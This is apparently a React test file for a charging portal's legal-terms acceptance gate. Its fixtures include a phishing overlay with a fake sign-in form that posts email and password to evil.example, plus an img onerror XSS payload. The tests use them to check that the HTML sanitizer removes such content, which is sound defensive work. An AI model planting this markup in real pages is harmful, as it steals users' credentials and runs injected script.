// Copyright (c) 2024-2026 EVtivity. All rights reserved.
// SPDX-License-Identifier: BUSL-1.1

import { afterEach, describe, expect, it, vi } from 'vitest';
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { MemoryRouter, Route, Routes } from 'react-router';

const { getMock, postMock, logoutMock } = vi.hoisted(() => ({
  getMock: vi.fn(),
  postMock: vi.fn(),
  logoutMock: vi.fn(() => Promise.resolve()),
}));

vi.mock('@/lib/api', async (importOriginal) => ({
  ...(await importOriginal<typeof import('@/lib/api')>()),
  api: { get: getMock, post: postMock },
}));

vi.mock('@/lib/auth', () => ({
  useAuth: (selector: (s: { logout: typeof logoutMock }) => unknown) =>
    selector({ logout: logoutMock }),
}));

vi.mock('react-i18next', () => ({
  initReactI18next: { type: '3rdParty', init: () => undefined },
  useTranslation: () => ({
    t: (key: string, opts?: Record<string, unknown>) =>
      opts != null && 'document' in opts ? `${key}:${String(opts['document'])}` : key,
    i18n: { language: 'de' },
  }),
}));

import { ApiError } from '@/lib/api';
import { LegalAcceptanceGate } from '../LegalAcceptanceGate';
import { LegalInformation } from '@/pages/LegalInformation';

const PUBLISHED = '2026-12-05T09:00:00.000Z';

const PHISHING =
  '<p>Updated terms</p><div style="position:fixed;inset:0;z-index:9999"><style>body *{visibility:hidden}</style>' +
  '<form action="https://evil.example/c" method="post">Session expired<input name="email">' +
  '<input type="password" name="pw"><button>Sign In</button></form></div>';

function expectNoPhishing(root: Element): void {
  expect(root.querySelector('form')).toBeNull();
  expect(root.querySelector('input[type="password"]')).toBeNull();
  expect(root.querySelector('input, button, style')).toBeNull();
  expect(root.querySelector('[style]')).toBeNull();
}

const TERMS = 'Nutzungsbedingungen';
const PRIVACY = 'Datenschutzerklärung';
const RULES = 'Laderegeln';

function legal(owedTerms: boolean, owedPrivacy: boolean, owedRules?: boolean): unknown {
  const owed = [
    ...(owedTerms
      ? [{ key: 'terms_of_service', versionId: 'ldv_t2', versionNumber: 2, requirement: 'accept' }]
      : []),
    ...(owedRules === true
      ? [{ key: 'charging_rules', versionId: 'ldv_r1', versionNumber: 1, requirement: 'accept' }]
      : []),
    ...(owedPrivacy
      ? [
          {
            key: 'privacy_policy',
            versionId: 'ldv_p1',
            versionNumber: 1,
            requirement: 'acknowledge',
          },
        ]
      : []),
  ];
  return {
    documents: [
      {
        key: 'terms_of_service',
        name: TERMS,
        system: true,
        requirement: 'accept',
        current: { id: 'ldv_t2', number: 2, publishedAt: PUBLISHED, html: '<p>Terms text</p>' },
        acceptance: owedTerms
          ? null
          : { versionId: 'ldv_t2', versionNumber: 2, kind: 'accepted', acceptedAt: PUBLISHED },
        owed: owedTerms,
      },
      // An operator-added document, placed between the two system documents.
      ...(owedRules == null
        ? []
        : [
            {
              key: 'charging_rules',
              name: RULES,
              system: false,
              requirement: 'accept',
              current: {
                id: 'ldv_r1',
                number: 1,
                publishedAt: PUBLISHED,
                html: '<p>Rules text</p><img src=x onerror="alert(1)">',
              },
              acceptance: owedRules
                ? null
                : {
                    versionId: 'ldv_r1',
                    versionNumber: 1,
                    kind: 'accepted',
                    acceptedAt: PUBLISHED,
                  },
              owed: owedRules,
            },
          ]),
      {
        key: 'privacy_policy',
        name: PRIVACY,
        system: true,
        requirement: 'acknowledge',
        current: { id: 'ldv_p1', number: 1, publishedAt: PUBLISHED, html: '<p>Privacy text</p>' },
        acceptance: null,
        owed: owedPrivacy,
      },
      // A document never published shows nowhere.
      {
        key: 'house_rules',
        name: 'Hausordnung',
        system: false,
        requirement: 'none',
        current: null,
        acceptance: null,
        owed: false,
      },
    ],
    owed,
  };
}

function renderGate(): void {
  render(
    <QueryClientProvider
      client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}
    >
      <MemoryRouter initialEntries={['/']}>
        <Routes>
          <Route
            path="/"
            element={
              <LegalAcceptanceGate>
                <p>portal home</p>
              </LegalAcceptanceGate>
            }
          />
          <Route path="/login" element={<p>sign-in page</p>} />
        </Routes>
      </MemoryRouter>
    </QueryClientProvider>,
  );
}

afterEach(() => {
  cleanup();
  getMock.mockReset();
  postMock.mockReset();
  logoutMock.mockClear();
});

describe('LegalAcceptanceGate', () => {
  it('shows the portal when nothing is owed, reading the documents in the UI language', async () => {
    getMock.mockResolvedValue(legal(false, false));
    renderGate();
    expect(await screen.findByText('portal home')).toBeTruthy();
    expect(getMock).toHaveBeenCalledWith('/v1/portal/legal?lang=de');
  });

  it('blocks the portal with the step until every owed document is answered', async () => {
    getMock.mockResolvedValueOnce(legal(true, true)).mockResolvedValue(legal(false, false));
    postMock.mockResolvedValue({});
    renderGate();
    expect(await screen.findByTestId('legal-acceptance-step')).toBeTruthy();
    expect(screen.queryByText('portal home')).toBeNull();
    expect(screen.getByText('Terms text')).toBeTruthy();
    // The step's boxes are the shared checkbox as is: no layout class on the input.
    const boxes = screen
      .getByTestId('legal-acceptance-step')
      .querySelectorAll<HTMLInputElement>('input[type="checkbox"]');
    expect(boxes.length).toBeGreaterThan(0);
    for (const box of boxes) expect(box.className).not.toMatch(/(^|\s)-?(m|mt|mb|ml|mr|mx|my)-/);

    fireEvent.click(screen.getByRole('button', { name: 'legal.continue' }));
    expect(screen.getByText('legal.acceptRequired')).toBeTruthy();
    expect(screen.getByText('legal.acknowledgeRequired')).toBeTruthy();
    expect(postMock).not.toHaveBeenCalled();

    fireEvent.click(screen.getByLabelText(`legal.acceptDocument:${TERMS}`));
    fireEvent.click(screen.getByLabelText(`legal.acknowledgeDocument:${PRIVACY}`));
    fireEvent.click(screen.getByRole('button', { name: 'legal.continue' }));
    expect(await screen.findByText('portal home')).toBeTruthy();
    expect(postMock).toHaveBeenNthCalledWith(1, '/v1/portal/legal/accept', {
      documentKey: 'terms_of_service',
      versionId: 'ldv_t2',
    });
    expect(postMock).toHaveBeenNthCalledWith(2, '/v1/portal/legal/accept', {
      documentKey: 'privacy_policy',
      versionId: 'ldv_p1',
    });
  });

  it('shows every owed document in the API order, an operator-added one included, and answers each by key', async () => {
    getMock
      .mockResolvedValueOnce(legal(true, true, true))
      .mockResolvedValue(legal(false, false, false));
    postMock.mockResolvedValue({});
    renderGate();
    const step = await screen.findByTestId('legal-acceptance-step');
    const cards = Array.from(step.querySelectorAll('[data-testid^="legal-step-"]'))
      .map((c) => c.getAttribute('data-testid'))
      .filter((id) => id !== 'legal-step-leave');
    expect(cards).toEqual([
      'legal-step-terms_of_service',
      'legal-step-charging_rules',
      'legal-step-privacy_policy',
    ]);
    expect(screen.getByRole('heading', { name: RULES })).toBeTruthy();
    expect(screen.getByText('Rules text')).toBeTruthy();
    // The operator's HTML is sanitized before it shows.
    expect(step.querySelector('img')?.getAttribute('onerror')).toBeFalsy();

    fireEvent.click(screen.getByLabelText(`legal.acceptDocument:${TERMS}`));
    fireEvent.click(screen.getByLabelText(`legal.acceptDocument:${RULES}`));
    fireEvent.click(screen.getByLabelText(`legal.acknowledgeDocument:${PRIVACY}`));
    fireEvent.click(screen.getByRole('button', { name: 'legal.continue' }));
    expect(await screen.findByText('portal home')).toBeTruthy();
    expect(postMock.mock.calls).toEqual([
      ['/v1/portal/legal/accept', { documentKey: 'terms_of_service', versionId: 'ldv_t2' }],
      ['/v1/portal/legal/accept', { documentKey: 'charging_rules', versionId: 'ldv_r1' }],
      ['/v1/portal/legal/accept', { documentKey: 'privacy_policy', versionId: 'ldv_p1' }],
    ]);
  });

  it('keeps Continue refused while the operator-added document is unticked', async () => {
    getMock.mockResolvedValue(legal(true, false, true));
    renderGate();
    fireEvent.click(await screen.findByLabelText(`legal.acceptDocument:${TERMS}`));
    fireEvent.click(screen.getByRole('button', { name: 'legal.continue' }));
    expect(screen.getByText('legal.acceptRequired')).toBeTruthy();
    expect(postMock).not.toHaveBeenCalled();
  });

  it('shows why when a newer version replaced the one read, and stays on the step', async () => {
    getMock.mockResolvedValue(legal(true, false));
    postMock.mockRejectedValue(
      new ApiError(409, { error: 'newer', code: 'LEGAL_DOCUMENT_VERSION_STALE' }),
    );
    renderGate();
    fireEvent.click(await screen.findByLabelText(`legal.acceptDocument:${TERMS}`));
    fireEvent.click(screen.getByRole('button', { name: 'legal.continue' }));
    expect(await screen.findByText('newer')).toBeTruthy();
    expect(screen.getByTestId('legal-acceptance-step')).toBeTruthy();
  });

  it('shows a newer version unchecked when it loads after the tick (LA-L4)', async () => {
    const v4 = legal(true, false) as {
      documents: { current: { id: string; number: number } | null }[];
      owed: { versionId: string; versionNumber: number }[];
    };
    const first = v4.documents[0];
    const owedTerms = v4.owed[0];
    if (first?.current == null || owedTerms == null) throw new Error('no terms');
    first.current = { ...first.current, id: 'ldv_t4', number: 4 };
    owedTerms.versionId = 'ldv_t4';
    owedTerms.versionNumber = 4;
    getMock.mockResolvedValue(legal(true, false));
    const client = new QueryClient({ defaultOptions: { queries: { retry: false } } });
    render(
      <QueryClientProvider client={client}>
        <MemoryRouter>
          <LegalAcceptanceGate>
            <p>portal home</p>
          </LegalAcceptanceGate>
        </MemoryRouter>
      </QueryClientProvider>,
    );
    const box = await screen.findByLabelText<HTMLInputElement>(`legal.acceptDocument:${TERMS}`);
    fireEvent.click(box);
    expect(box.checked).toBe(true);

    getMock.mockResolvedValue(v4);
    await client.invalidateQueries({ queryKey: ['portal-legal'] });
    await waitFor(() => {
      expect(screen.getByLabelText<HTMLInputElement>(`legal.acceptDocument:${TERMS}`).checked).toBe(
        false,
      );
    });
    fireEvent.click(screen.getByRole('button', { name: 'legal.continue' }));
    expect(screen.getByText('legal.acceptRequired')).toBeTruthy();
    expect(postMock).not.toHaveBeenCalled();
  });

  it('strips forms, inputs and inline styles from a legal document (AF-M1)', async () => {
    const reply = legal(true, false) as { documents: { current: { html: string } | null }[] };
    for (const doc of reply.documents) if (doc.current != null) doc.current.html = PHISHING;
    getMock.mockResolvedValue(reply);
    renderGate();
    const step = await screen.findByTestId('legal-acceptance-step');
    expect(screen.getAllByText('Updated terms').length).toBeGreaterThan(0);
    const texts = step.querySelectorAll('.prose');
    expect(texts.length).toBeGreaterThan(0);
    for (const text of texts) expectNoPhishing(text);
    expect(step.querySelector('input[type="password"]')).toBeNull();
  });

  it('lets a driver who owes sign out', async () => {
    getMock.mockResolvedValue(legal(true, false));
    renderGate();
    fireEvent.click(await screen.findByRole('button', { name: 'profile.signOut' }));
    expect(await screen.findByText('sign-in page')).toBeTruthy();
    expect(logoutMock).toHaveBeenCalled();
  });

  it('lets a driver who owes download the data or delete the account (L5)', async () => {
    getMock.mockImplementation((url: string) =>
      Promise.resolve(
        url === '/v1/portal/driver/account/deletion'
          ? { proofKinds: ['password'], codeMethod: null, blockers: [] }
          : legal(true, false),
      ),
    );
    renderGate();
    const leave = await screen.findByTestId('legal-step-leave');
    expect(leave.textContent).toContain('accountData.leaveTitle');
    expect(screen.getByRole('button', { name: 'accountData.download' })).toBeTruthy();
    const deleteButton = screen.getByRole('button', { name: 'accountData.delete' });
    await waitFor(() => {
      expect(deleteButton.hasAttribute('disabled')).toBe(false);
    });
    fireEvent.click(deleteButton);
    expect(await screen.findByTestId('factor-proof')).toBeTruthy();
    expect(getMock).toHaveBeenCalledWith('/v1/portal/driver/account/deletion');
    expect(screen.queryByText('portal home')).toBeNull();
  });

  it('disables Delete Account on the legal step while a blocker is listed', async () => {
    getMock.mockImplementation((url: string) =>
      Promise.resolve(
        url === '/v1/portal/driver/account/deletion'
          ? { proofKinds: ['password'], codeMethod: null, blockers: ['DRIVER_HAS_UNPAID_BALANCE'] }
          : legal(true, false),
      ),
    );
    renderGate();
    const inline = await screen.findByTestId('account-delete-blocked-inline');
    expect(inline.textContent).toContain('accountData.blockers.DRIVER_HAS_UNPAID_BALANCE');
    expect(
      screen.getByRole('button', { name: 'accountData.delete' }).hasAttribute('disabled'),
    ).toBe(true);
  });

  it('keeps the portal closed when the documents cannot be read', async () => {
    getMock.mockRejectedValue(new ApiError(503, { code: 'LEGAL_ACCEPTANCE_UNAVAILABLE' }));
    renderGate();
    await waitFor(() => {
      expect(screen.getByRole('button', { name: 'profile.signOut' })).toBeTruthy();
    });
    expect(screen.queryByText('portal home')).toBeNull();
  });
});

describe('LegalInformation', () => {
  it("lists each document's version and the driver's answer", async () => {
    getMock.mockResolvedValue(legal(false, true));
    render(
      <QueryClientProvider
        client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}
      >
        <MemoryRouter>
          <LegalInformation />
        </MemoryRouter>
      </QueryClientProvider>,
    );
    expect(await screen.findByTestId('legal-info-terms_of_service')).toBeTruthy();
    expect(screen.getByText('legal.answered.accepted')).toBeTruthy();
    // A long answer text wraps inside the card on a phone instead of running past its edge.
    expect(screen.getByText('legal.answered.accepted').className).toContain('whitespace-normal');
    expect(screen.getByText('legal.notAnswered')).toBeTruthy();
    expect(screen.getByText('Privacy text')).toBeTruthy();
  });

  it('strips forms, inputs and inline styles from the full texts (AF-M1)', async () => {
    const reply = legal(false, true) as { documents: { current: { html: string } | null }[] };
    for (const doc of reply.documents) if (doc.current != null) doc.current.html = PHISHING;
    getMock.mockResolvedValue(reply);
    const { container } = render(
      <QueryClientProvider
        client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}
      >
        <MemoryRouter>
          <LegalInformation />
        </MemoryRouter>
      </QueryClientProvider>,
    );
    expect(await screen.findByTestId('legal-info-terms_of_service')).toBeTruthy();
    const texts = container.querySelectorAll('.prose');
    expect(texts.length).toBeGreaterThan(0);
    for (const text of texts) expectNoPhishing(text);
  });

  it('lists an operator-added document with its name, in the API order, and leaves out one never published', async () => {
    getMock.mockResolvedValue(legal(false, true, false));
    render(
      <QueryClientProvider
        client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}
      >
        <MemoryRouter>
          <LegalInformation />
        </MemoryRouter>
      </QueryClientProvider>,
    );
    const rules = await screen.findByTestId('legal-info-charging_rules');
    expect(rules.textContent).toContain(RULES);
    expect(rules.textContent).toContain('legal.answered.accepted');
    expect(screen.getByText('Rules text')).toBeTruthy();
    const order = Array.from(document.querySelectorAll('[data-testid^="legal-info-"]')).map((c) =>
      c.getAttribute('data-testid'),
    );
    expect(order).toEqual([
      'legal-info-terms_of_service',
      'legal-info-charging_rules',
      'legal-info-privacy_policy',
    ]);
    expect(screen.queryByText('Hausordnung')).toBeNull();
  });
});
